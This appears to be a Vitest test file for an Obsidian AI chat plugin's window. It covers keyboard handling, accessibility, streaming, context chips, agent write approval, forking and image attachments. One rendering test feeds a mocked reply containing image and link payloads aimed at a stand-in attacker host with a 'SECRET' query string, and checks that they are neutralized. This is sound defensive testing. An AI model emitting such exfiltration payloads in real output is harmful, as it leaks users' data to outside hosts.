// Chat window behaviour (wave 3 UI): keyboard and suggestions (A27, A39),
// accessibility (A41, A85), incremental rendering (A38), safe rendering (A49),
// render component (A77), insert without navigation (A78), geometry (A79),
// sidebar hand-off (A44), context chip (A31/A24/A60/A61), usage readout,
// tool inspector, agent write approval (A50), edit-last, chat picker.
import { describe, it, expect, vi, beforeEach, afterEach } from "vitest";
import type { LLMRequest } from "../../providers/provider-interface";

const h = vi.hoisted(() => ({
  notices: [] as string[],
  calls: [] as LLMRequest[],
  script: null as unknown as (req: LLMRequest) => AsyncGenerator<string, void, unknown>,
  agentCalls: [] as Array<Record<string, unknown>>,
  agentScript: null as unknown as (args: Record<string, unknown>) => AsyncGenerator<Record<string, unknown>, void, unknown>,
  renders: [] as Array<{ md: string; sourcePath: string; component: unknown }>,
}));

// Tiny markdown → HTML stand-in so the safety passes see real elements.
function toHtml(md: string): string {
  const blocks: string[] = [];
  let out = md.replace(/```[^\n]*\n([\s\S]*?)```/g, (_m, code: string) => {
    blocks.push(`<pre><code>${code.replace(/</g, "&lt;")}</code></pre>`);
    return `\u0000${blocks.length - 1}\u0000`;
  });
  out = out
    .replace(/!\[([^\]]*)\]\(([^)\s]+)\)/g, '<img alt="$1" src="$2">')
    .replace(/\[([^\]]*)\]\(([^)\s]+)\)/g, '<a href="$2">$1</a>');
  return `<p>${out.replace(/\u0000(\d+)\u0000/g, (_m, i: string) => blocks[Number(i)])}</p>`;
}

vi.mock("obsidian", async (importOriginal) => {
  const actual = await importOriginal<Record<string, unknown>>();
  class Notice {
    constructor(public message: string) {
      h.notices.push(message);
    }
    hide(): void {}
    setMessage(): void {}
  }
  const MarkdownRenderer = {
    render: vi.fn(async (_app: unknown, md: string, el: HTMLElement, sourcePath: string, component: unknown) => {
      h.renders.push({ md, sourcePath, component });
      el.innerHTML = toHtml(md);
    }),
  };
  return { ...actual, Notice, MarkdownRenderer };
});

vi.mock("../../providers/provider-interface", async (importOriginal) => {
  const actual = await importOriginal<Record<string, unknown>>();
  return {
    ...actual,
    getProvider: vi.fn(() => ({
      stream: (req: LLMRequest) => {
        h.calls.push(req);
        return h.script(req);
      },
    })),
    getProviderFor: vi.fn(() => ({
      stream: (req: LLMRequest) => {
        h.calls.push(req);
        return h.script(req);
      },
    })),
  };
});

vi.mock("../../agent-loop", async (importOriginal) => {
  const actual = await importOriginal<Record<string, unknown>>();
  return {
    ...actual,
    runClaudeAgent: vi.fn((args: Record<string, unknown>) => {
      h.agentCalls.push(args);
      return h.agentScript(args);
    }),
  };
});

import { MarkdownView, TFile } from "obsidian";
import { BarChat, BarChatConfig } from "../../bar-chat";
import type { ChatStore } from "../../chat-store";
import { clearScoutCache } from "../../chat/prompt-builder";
import { FORK_BUSY_NOTICE } from "../../chat/fork";
import type { GStackSettings } from "../../settings";
import type { Skill } from "../../skill-loader";
import { held, installDom, makeSettings, makeSkill, makeStore, makeVault, reply, until, flush, FakeVault } from "./harness";

installDom();

interface Mounted {
  bar: BarChat;
  root: HTMLElement;
  input: HTMLTextAreaElement;
  send(text: string): void;
  q<T extends HTMLElement = HTMLElement>(sel: string): T | null;
  qa(sel: string): HTMLElement[];
}

let vault: FakeVault;
let store: ChatStore;
let settings: GStackSettings;
let skills: Map<string, Skill>;
const bars: BarChat[] = [];

function mount(opts: { embedded?: boolean; extra?: Partial<BarChatConfig> } = {}): Mounted {
  const host = opts.embedded ? document.body.appendChild(document.createElement("div")) : undefined;
  const bar = new BarChat({
    app: vault.app,
    settings,
    getSkills: () => skills,
    chatStore: store,
    host,
    followActiveLeaf: !opts.embedded,
    ...opts.extra,
  });
  bars.push(bar);
  const root = (host ?? document.body.lastElementChild) as HTMLElement;
  const input = root.querySelector(".gstack-bar2-input") as HTMLTextAreaElement;
  const sendBtn = root.querySelector(".gstack-bar2-send") as HTMLButtonElement;
  return {
    bar,
    root,
    input,
    send(text: string) {
      input.value = text;
      sendBtn.click();
    },
    q: <T extends HTMLElement>(sel: string) => root.querySelector(sel) as T | null,
    qa: (sel: string) => [...root.querySelectorAll(sel)] as HTMLElement[],
  };
}

async function settle(bar: BarChat): Promise<void> {
  await until(() => !bar.isBusy());
  await flush();
}

function key(el: HTMLElement, init: KeyboardEventInit): KeyboardEvent {
  const e = new KeyboardEvent("keydown", { bubbles: true, cancelable: true, ...init });
  el.dispatchEvent(e);
  return e;
}

async function typeInto(input: HTMLTextAreaElement, text: string): Promise<void> {
  input.value = text;
  input.selectionStart = input.selectionEnd = text.length;
  input.dispatchEvent(new Event("input"));
  await new Promise((r) => setTimeout(r, 90));
}

function activeEditor(path: string, value: string, selection = ""): MarkdownView {
  const view = new MarkdownView();
  view.file = vault.files.get(path)!;
  view.editor.getValue = vi.fn(() => value);
  (view.editor as unknown as { getSelection: () => string }).getSelection = vi.fn(() => selection);
  vault.app.workspace.getActiveViewOfType = vi.fn(() => view) as never;
  return view;
}

beforeEach(() => {
  document.body.replaceChildren();
  h.notices.length = 0;
  h.calls.length = 0;
  h.agentCalls.length = 0;
  h.renders.length = 0;
  h.script = reply("Hello there, this is a reply.");
  vault = makeVault({ "A.md": "Alpha note body v1", "B.md": "Bravo note body", "Pricing.md": "Tier two costs 20" });
  vault.setActive("A.md");
  store = makeStore(vault.app);
  settings = makeSettings();
  skills = new Map([["research", makeSkill()]]);
  clearScoutCache();
});

afterEach(() => {
  while (bars.length) bars.pop()!.destroy();
  vi.useRealTimers();
});

describe("slash suggestions and Enter (A27, A85)", () => {
  it("opens only at the start of a line, with combobox wiring", async () => {
    const m = mount();
    m.bar.show();
    await typeInto(m.input, "see /res");
    expect(m.q(".gstack-bar2-popup")!.classList.contains("gstack-hidden")).toBe(true);
    await typeInto(m.input, "/res");
    const popup = m.q(".gstack-bar2-popup")!;
    expect(popup.classList.contains("gstack-hidden")).toBe(false);
    expect(m.input.getAttribute("role")).toBe("combobox");
    expect(m.input.getAttribute("aria-expanded")).toBe("true");
    expect(m.input.getAttribute("aria-controls")).toBe(popup.id);
    await typeInto(m.input, "line one\n/res");
    expect(popup.classList.contains("gstack-hidden")).toBe(false);
  });

  it("plain Enter sends what was typed when nothing is highlighted", async () => {
    const m = mount();
    m.bar.show();
    await typeInto(m.input, "/re");
    key(m.input, { key: "Enter" });
    await settle(m.bar);
    expect(store.getSessions()[0].messages[0].content).toBe("/re");
  });

  it("ArrowDown highlights (aria-activedescendant) and Enter then accepts; Tab accepts the first", async () => {
    const m = mount();
    m.bar.show();
    await typeInto(m.input, "/re");
    key(m.input, { key: "ArrowDown" });
    const opt = m.q(".gstack-bar2-popup-item.selected")!;
    expect(m.input.getAttribute("aria-activedescendant")).toBe(opt.id);
    key(m.input, { key: "Enter" });
    expect(m.input.value).toBe("/research ");
    expect(h.calls).toHaveLength(0);

    await typeInto(m.input, "/re");
    key(m.input, { key: "Tab" });
    expect(m.input.value).toBe("/research ");
  });
});

describe("keyboard and focus (A39, A41)", () => {
  it("Escape anywhere in the window stops a running reply; the input is never disabled", async () => {
    const gate = held("partial");
    h.script = gate.script;
    const m = mount();
    m.bar.show();
    m.send("q");
    await until(() => h.calls.length === 1);
    expect(m.input.disabled).toBe(false);
    key(m.q(".gstack-bar2-conversation")!, { key: "Escape" });
    await settle(m.bar);
    expect(h.calls[0].signal?.aborted).toBe(true);
    expect(m.bar.isVisible()).toBe(true);
  });

  it("focus returns to the input when the reply is done", async () => {
    const m = mount();
    m.bar.show();
    m.send("q");
    (document.activeElement as HTMLElement | null)?.blur();
    await settle(m.bar);
    expect(document.activeElement).toBe(m.input);
  });

  it("a hidden floating bar is inert; showing it restores it", () => {
    const m = mount();
    const container = m.q(".gstack-bar2-container") ?? m.root;
    expect(container.hasAttribute("inert")).toBe(true);
    expect(container.getAttribute("aria-hidden")).toBe("true");
    m.bar.show();
    expect(container.hasAttribute("inert")).toBe(false);
    key(m.input, { key: "Escape" });
    expect(m.bar.isVisible()).toBe(false);
    expect(container.hasAttribute("inert")).toBe(true);
  });
});

describe("rendering (A38, A49, A77, A85)", () => {
  it("keeps earlier messages in place across turns and marks the conversation as a log", async () => {
    const m = mount();
    m.bar.show();
    m.send("first");
    await settle(m.bar);
    const firstUser = m.q(".gstack-bar2-msg-user")!;
    h.script = reply("second reply");
    m.send("second");
    await settle(m.bar);
    expect(m.q(".gstack-bar2-msg-user")).toBe(firstUser);
    expect(m.qa(".gstack-bar2-msg-assistant")).toHaveLength(2);
    expect(m.q(".gstack-bar2-msg-streaming")).toBeNull();
    const log = m.q(".gstack-bar2-conversation")!;
    expect(log.getAttribute("role")).toBe("log");
    expect(log.getAttribute("aria-busy")).toBe("false");
  });

  it("streams by appending text in place", async () => {
    const gate = held("Hello");
    h.script = gate.script;
    const m = mount();
    m.bar.show();
    m.send("q");
    await until(() => !!m.q(".gstack-bar2-live-text")?.textContent);
    const textEl = m.q(".gstack-bar2-live-text")!;
    expect(textEl.textContent).toBe("Hello");
    gate.release();
    await settle(m.bar);
    expect(m.root.textContent).toContain("Hello done");
  });

  it("does not follow new text when scrolled up; shows Jump to latest", async () => {
    const gate = held("x");
    h.script = gate.script;
    const m = mount();
    m.bar.show();
    m.send("q");
    await until(() => h.calls.length === 1);
    const conv = m.q(".gstack-bar2-conversation")!;
    Object.defineProperty(conv, "scrollHeight", { configurable: true, value: 1000 });
    Object.defineProperty(conv, "clientHeight", { configurable: true, value: 200 });
    conv.scrollTop = 100;
    conv.dispatchEvent(new Event("scroll"));
    gate.release();
    await settle(m.bar);
    const pill = m.q(".gstack-bar2-jump-latest")!;
    expect(pill.classList.contains("gstack-hidden")).toBe(false);
    expect(conv.scrollTop).toBe(100);
    pill.click();
    await flush();
    expect(pill.classList.contains("gstack-hidden")).toBe(true);
  });

  it("remote images and links in a reply are neutralized; the renderer gets a child component and the note path", async () => {
    h.script = reply('Done. ![x](https://evil.example/?d=SECRET) <img src="https://evil.example/2"> [docs](https://evil.example/l)');
    const m = mount();
    m.bar.show();
    m.send("summarize");
    await settle(m.bar);
    const content = m.q(".gstack-bar2-msg-assistant .gstack-bar2-msg-content")!;
    expect(content.querySelector("img")).toBeNull();
    expect(content.textContent).toContain("https://evil.example/?d=SECRET");
    expect(content.querySelector("a[href]")).toBeNull();
    const last = h.renders[h.renders.length - 1];
    expect(last.md).not.toContain("![x]");
    expect(last.md).toContain("&lt;img");
    expect(last.sourcePath).toBe("A.md");
    expect(last.component).not.toBe(m.bar);
  });

  it("code blocks get a copy button", async () => {
    h.script = reply("Here:\n```js\nconst a = 1;\n```\n");
    const m = mount();
    m.bar.show();
    m.send("code please");
    await settle(m.bar);
    const writeText = vi.fn().mockResolvedValue(undefined);
    Object.assign(navigator, { clipboard: { writeText } });
    const btn = m.q<HTMLButtonElement>(".gstack-bar2-code-copy")!;
    btn.click();
    await flush();
    expect(writeText).toHaveBeenCalledWith("const a = 1;\n");
    expect(btn.textContent).toBe("Copied");
  });

  it("reply actions appear only on the latest reply", async () => {
    const m = mount();
    m.bar.show();
    m.send("one");
    await settle(m.bar);
    m.send("two");
    await settle(m.bar);
    const replies = m.qa(".gstack-bar2-msg-assistant");
    expect(replies[0].querySelector(".gstack-bar2-msg-actions")).toBeNull();
    expect(replies[1].querySelector(".gstack-bar2-msg-actions")?.textContent).toContain("Insert at cursor");
  });
});

describe("ASK form accessibility (A85)", () => {
  async function askSession(content: string): Promise<Mounted> {
    const s = await store.createSession("A.md", "A");
    await store.addMessage(s.id, "user", "plan");
    await store.addMessage(s.id, "assistant", content);
    const m = mount({ embedded: true });
    await m.bar.setSession(s.id);
    await flush();
    return m;
  }

  it("option groups are fieldsets with a legend; Enter on a checkbox toggles and never sends", async () => {
    const m = await askSession('<ASK>{"question": "Which?", "type": "multi", "options": ["A", "B"]}</ASK>');
    expect(m.q("fieldset.gstack-bar2-ask-row legend.gstack-bar2-ask-question")).not.toBeNull();
    const box = m.q<HTMLInputElement>('.gstack-bar2-ask input[type="checkbox"]')!;
    key(box, { key: "Enter" });
    await flush();
    expect(box.checked).toBe(true);
    expect(h.calls).toHaveLength(0);
  });

  it("an empty form is not sent as '(no answer)'", async () => {
    const m = await askSession("<ASK>Which year?</ASK>");
    m.q<HTMLButtonElement>(".gstack-bar2-ask-submit")!.click();
    await flush();
    expect(h.calls).toHaveLength(0);
    expect(m.q(".gstack-bar2-ask-error")!.classList.contains("gstack-hidden")).toBe(false);
  });
});

describe("Insert / Append (A78)", () => {
  it("writes to the chat's note in the background without navigating, with Undo", async () => {
    let text = "Alpha note body v1";
    vault.app.vault.read = vi.fn(async () => text) as never;
    vault.app.vault.modify = vi.fn(async (_f: TFile, t: string) => {
      text = t;
    }) as never;
    const m = mount();
    m.bar.show();
    m.send("hi");
    await settle(m.bar);
    const append = m.qa(".gstack-bar2-action-btn").find((b) => b.textContent === "Append")!;
    append.click();
    await until(() => !!m.q(".gstack-bar2-undo"));
    expect(text).toBe("Alpha note body v1\n\nHello there, this is a reply.");
    expect(vault.app.workspace.getLeaf).not.toHaveBeenCalled();
    m.q<HTMLButtonElement>(".gstack-bar2-undo button")!.click();
    await until(() => text === "Alpha note body v1");
  });
});

describe("geometry (A79)", () => {
  it("clamps a restored off-screen position and an oversized card", () => {
    const m = mount({ extra: { initialGeometry: { left: 9000, top: 9000, width: 5000, height: 5000 } } });
    const container = m.root as HTMLElement;
    const card = m.q(".gstack-bar2-card")!;
    expect(parseFloat(container.style.left)).toBeLessThan(window.innerWidth);
    expect(parseFloat(container.style.top)).toBeLessThan(window.innerHeight);
    expect(parseFloat(card.style.width)).toBeLessThanOrEqual(window.innerWidth - 16);
    container.style.left = "8000px";
    m.bar.clampToViewport();
    expect(parseFloat(container.style.left)).toBeLessThan(window.innerWidth);
  });

  it("a cleared settings.barGeometry (Reset bar position) resets the bar on show", () => {
    const m = mount({ extra: { initialGeometry: { left: 10, top: 10, width: 500, height: 300 } } });
    const container = m.root as HTMLElement;
    expect(container.style.left).toBe("10px");
    delete settings.barGeometry;
    m.bar.show();
    expect(container.style.left).toBe("");
    expect(m.q(".gstack-bar2-card")!.style.width).toBe("");
  });
});

describe("open in sidebar (A44)", () => {
  function sidebarButton(m: Mounted): HTMLButtonElement {
    return m.qa(".gstack-bar2-toolbar-btn").find((b) => b.getAttribute("aria-label") === "Open in sidebar") as HTMLButtonElement;
  }

  it("hands the current session to config.openSidebar and hides the bar", async () => {
    const openSidebar = vi.fn();
    const m = mount({ extra: { openSidebar } });
    m.bar.show();
    m.send("hi");
    await settle(m.bar);
    sidebarButton(m).click();
    await flush();
    expect(openSidebar).toHaveBeenCalledWith(store.getSessions()[0].id);
    expect(m.bar.isVisible()).toBe(false);
  });

  it("without the callback, reuses the existing sidebar leaf (no duplicates) and opens the session", async () => {
    const openSession = vi.fn();
    const leaf = { view: { openSession } };
    vault.app.workspace.getLeavesOfType = vi.fn(() => [leaf]) as never;
    const m = mount();
    m.bar.show();
    m.send("hi");
    await settle(m.bar);
    sidebarButton(m).click();
    await flush();
    expect(vault.app.workspace.getRightLeaf).not.toHaveBeenCalled();
    expect(vault.app.workspace.revealLeaf).toHaveBeenCalledWith(leaf);
    expect(openSession).toHaveBeenCalledWith(store.getSessions()[0].id);
    expect(m.bar.isVisible()).toBe(false);
  });
});

describe("context chip (A31, A24, A60, A61)", () => {
  it("shows what was sent, failed mentions as warnings, and the provider/model", async () => {
    const m = mount();
    m.bar.show();
    m.send("see [[Pricing]] and [[Nope]]");
    await settle(m.bar);
    expect(m.q(".gstack-bar2-context-chip")!.textContent).toMatch(/^Context: A.*1 mention/);
    expect(m.q(".gstack-bar2-chip-warning")!.textContent).toContain("[[Nope]] wasn't found");
    expect(m.q(".gstack-bar2-model-chip")!.textContent).toContain("openai");
    m.q<HTMLButtonElement>(".gstack-bar2-context-chip")!.click();
    const panel = m.q(".gstack-bar2-context-panel")!;
    expect(panel.classList.contains("gstack-hidden")).toBe(false);
    expect(panel.textContent).toContain("A (open note)");
    expect(panel.textContent).toContain("@Pricing");
  });

  it("sends unsaved editor text and the selection of the chat's note", async () => {
    activeEditor("A.md", "LIVE UNSAVED TEXT", "rewrite this part");
    const m = mount();
    m.bar.show();
    m.send("rewrite this");
    await settle(m.bar);
    expect(h.calls[0].systemPrompt).toContain("LIVE UNSAVED TEXT");
    expect(h.calls[0].systemPrompt).toMatch(/<selection[^>]*>[\s\S]*rewrite this part/);
    expect(m.q(".gstack-bar2-context-chip")!.textContent).toContain("selection");
  });

  it("the backlinks toggle adds notes that link to the open note", async () => {
    vault.app.metadataCache.resolvedLinks = { "B.md": { "A.md": 1 } };
    const m = mount();
    m.bar.show();
    m.send("without");
    await settle(m.bar);
    expect(h.calls[0].systemPrompt).not.toContain("Bravo note body");
    m.q<HTMLButtonElement>(".gstack-bar2-context-chip")!.click();
    const box = m.q<HTMLInputElement>(".gstack-bar2-backlinks-toggle input")!;
    box.checked = true;
    box.dispatchEvent(new Event("change"));
    m.send("with");
    await settle(m.bar);
    expect(h.calls[1].systemPrompt).toContain("Bravo note body");
  });

  it("shows the run's token usage when the provider reports it", async () => {
    h.script = async function* (req) {
      yield "ok answer";
      req.onUsage?.({ inputTokens: 1234, outputTokens: 56 });
      req.onStop?.({ reason: "complete" });
    };
    const m = mount();
    m.bar.show();
    m.send("q");
    await settle(m.bar);
    expect(m.q(".gstack-bar2-run-chip")!.textContent).toContain("1.2k in · 56 out tokens");
  });
});

describe("agent tools: inspector and write approval (A31, A50)", () => {
  it("shows expandable tool details and asks config.confirmWrite before a write", async () => {
    settings.provider = "claude";
    skills.set("digger", makeSkill({ name: "digger", agent: true, systemPrompt: "AGENT", allowedTools: ["write_note"] }));
    const confirmWrite = vi.fn().mockResolvedValue(false);
    h.agentScript = async function* (args) {
      const ok = await (args.confirmWrite as (i: unknown) => Promise<boolean>)({ path: "Drafts/x.md", before: null, after: "hi", mode: "write" });
      yield { type: "tool_call", id: "toolu_1", name: "write_note", input: { path: "Drafts/x.md", content: "hi" } };
      yield {
        type: "tool_result",
        id: "toolu_1",
        name: "write_note",
        output: ok ? "created Drafts/x.md" : "ERROR: the user declined the write to Drafts/x.md",
        isError: !ok,
        input: {},
        durationMs: 7,
        round: 0,
      };
      yield { type: "usage", usage: { inputTokens: 10, outputTokens: 5 }, round: 0 };
      yield { type: "text_delta", text: "Could not write." };
      yield { type: "done", stopReason: "end_turn", rounds: 1, usage: { inputTokens: 10, outputTokens: 5 }, toolChars: 10 };
    };
    const m = mount({ extra: { confirmWrite } });
    m.bar.show();
    m.send("/digger");
    await settle(m.bar);
    expect(confirmWrite).toHaveBeenCalledWith(expect.objectContaining({ path: "Drafts/x.md" }), expect.any(AbortSignal));
    const details = m.q("details.gstack-bar2-agent-tool-call")!;
    expect(details.classList.contains("gstack-bar2-agent-tool-error")).toBe(true);
    expect(details.textContent).toContain("declined");
    expect(details.textContent).toContain("round 1 · 7 ms");
    expect(m.q(".gstack-bar2-run-chip")!.textContent).toContain("10 in · 5 out");
  });
});

describe("edit last message", () => {
  it("replaces the last user turn and its reply, keeping earlier turns", async () => {
    const m = mount();
    m.bar.show();
    m.send("first");
    await settle(m.bar);
    h.script = reply("bad answer");
    m.send("secnod");
    await settle(m.bar);
    m.q<HTMLButtonElement>(".gstack-bar2-edit-btn")!.click();
    expect(m.input.value).toBe("secnod");
    expect(m.q(".gstack-bar2-edit-banner")!.classList.contains("gstack-hidden")).toBe(false);
    h.script = reply("good answer");
    m.send("second");
    await settle(m.bar);
    expect(store.getSessions()[0].messages.map((x) => x.content)).toEqual([
      "first",
      "Hello there, this is a reply.",
      "second",
      "good answer",
    ]);
  });
});

describe("chat picker in the floating bar", () => {
  it("lists this note's chats by display title and switches to the picked one", async () => {
    const older = await store.createSession("A.md", "A");
    await store.addMessage(older.id, "user", "older topic question");
    await store.addMessage(older.id, "assistant", "older answer");
    const m = mount();
    m.bar.show();
    await flush();
    m.qa(".gstack-bar2-toolbar-btn").find((b) => b.getAttribute("aria-label") === "Chats")!.click();
    const menu = m.q(".gstack-bar2-session-menu")!;
    const item = [...menu.querySelectorAll(".gstack-bar2-session-item")].find((b) =>
      b.textContent?.includes(store.getDisplayTitle(older))
    ) as HTMLButtonElement;
    expect(item).toBeTruthy();
    item.click();
    await flush();
    expect(m.bar.getCurrentSessionId()).toBe(older.id);
    expect(m.q(".gstack-bar2-session-menu")).toBeNull();
    expect(m.root.textContent).toContain("older answer");
  });
});

describe("fork from a message (A24)", () => {
  it("every message has a labelled Fork button; forking switches this window to the new chat", async () => {
    const m = mount();
    m.bar.show();
    m.send("one");
    await settle(m.bar);
    m.send("two");
    await settle(m.bar);
    const btns = m.qa(".gstack-bar2-fork-btn");
    expect(btns).toHaveLength(4);
    expect(btns.every((b) => b.getAttribute("aria-label") === "Fork from here")).toBe(true);
    const source = m.bar.getCurrentSessionId()!;
    btns[1].click();
    await until(() => m.bar.getCurrentSessionId() !== source);
    await flush();
    const fork = store.getSession(m.bar.getCurrentSessionId()!)!;
    expect(fork.messages.map((x) => x.content)).toEqual(["one", "Hello there, this is a reply."]);
    expect(fork.notePath).toBe("A.md");
    expect(fork.title).toBe("one (fork)");
    expect(store.getSession(source)!.messages).toHaveLength(4);
    expect(m.qa(".gstack-bar2-msg-user, .gstack-bar2-msg-assistant")).toHaveLength(2);
  });

  it("hides Fork while a reply runs and refuses to fork a chat whose reply is still running", async () => {
    const m = mount();
    m.bar.show();
    m.send("one");
    await settle(m.bar);
    const stale = m.qa(".gstack-bar2-fork-btn")[0];
    const gate = held("partial");
    h.script = gate.script;
    m.send("two");
    await until(() => m.bar.isBusy());
    await flush();
    expect(m.qa(".gstack-bar2-fork-btn")).toHaveLength(0);
    stale.click(); // a button rendered before the turn started
    await flush();
    expect(h.notices).toContain(FORK_BUSY_NOTICE);
    expect(store.getSessions()).toHaveLength(1);
    gate.release();
    await settle(m.bar);
  });
});

describe("image attachments in the composer", () => {
  const PNG_BYTES = new Uint8Array([137, 80, 78, 71, 13, 10, 26, 10]);

  function stubBinaryVault(): Map<string, ArrayBuffer> {
    const binaries = new Map<string, ArrayBuffer>();
    const v = vault.app.vault as unknown as Record<string, unknown>;
    v.createBinary = vi.fn(async (path: string, bytes: ArrayBuffer) => {
      binaries.set(path, bytes);
      return vault.add(path, "");
    });
    v.readBinary = vi.fn(async (f: TFile) => binaries.get(f.path));
    return binaries;
  }

  async function attach(m: Mounted): Promise<void> {
    const fileInput = m.q<HTMLInputElement>(".gstack-attach-input")!;
    const file = new File([PNG_BYTES], "shot.png", { type: "image/png" });
    Object.defineProperty(fileInput, "files", { value: [file], configurable: true });
    fileInput.dispatchEvent(new Event("change"));
    await until(() => m.q(".gstack-attach-chip"));
  }

  it("a picked image is saved with the message, shown on it, and reaches the provider request", async () => {
    const binaries = stubBinaryVault();
    const m = mount();
    m.bar.show();
    await attach(m);
    expect(m.q(".gstack-attach-btn")!.getAttribute("aria-label")).toBe("Attach image");
    m.send("what is in this picture?");
    await settle(m.bar);

    expect([...binaries.keys()].every((p) => p.startsWith("_agent/attachments/"))).toBe(true);
    expect(binaries.size).toBe(1);
    const saved = store.getSession(m.bar.getCurrentSessionId()!)!.messages[0];
    expect(saved.attachments).toHaveLength(1);
    expect(saved.attachments![0].mediaType).toBe("image/png");

    const sent = h.calls[h.calls.length - 1].messages.filter((x) => x.role === "user").pop()!;
    expect(sent.images).toHaveLength(1);
    expect(sent.images![0].mediaType).toBe("image/png");
    expect(sent.images![0].data).toBe(btoa(String.fromCharCode(...PNG_BYTES)));

    expect(m.q(".gstack-attach-sent")).not.toBeNull(); // the "Image 1 · size" line on the sent message
    expect(m.q(".gstack-attach-chip")).toBeNull(); // the composer is cleared after saving
  });

  it("a CLI provider says it can't receive images, with no request and nothing saved; the image stays", async () => {
    const binaries = stubBinaryVault();
    settings.provider = "claude-cli";
    const m = mount();
    m.bar.show();
    await attach(m);
    m.send("look at this");
    await flush();

    expect(h.notices.some((n) => n.includes("can't receive"))).toBe(true);
    expect(h.calls).toHaveLength(0);
    expect(binaries.size).toBe(0);
    expect(store.getSessions().flatMap((s) => s.messages)).toHaveLength(0);
    expect(m.q(".gstack-attach-chip")).not.toBeNull();
    expect(m.input.value).toBe("look at this");
  });
});
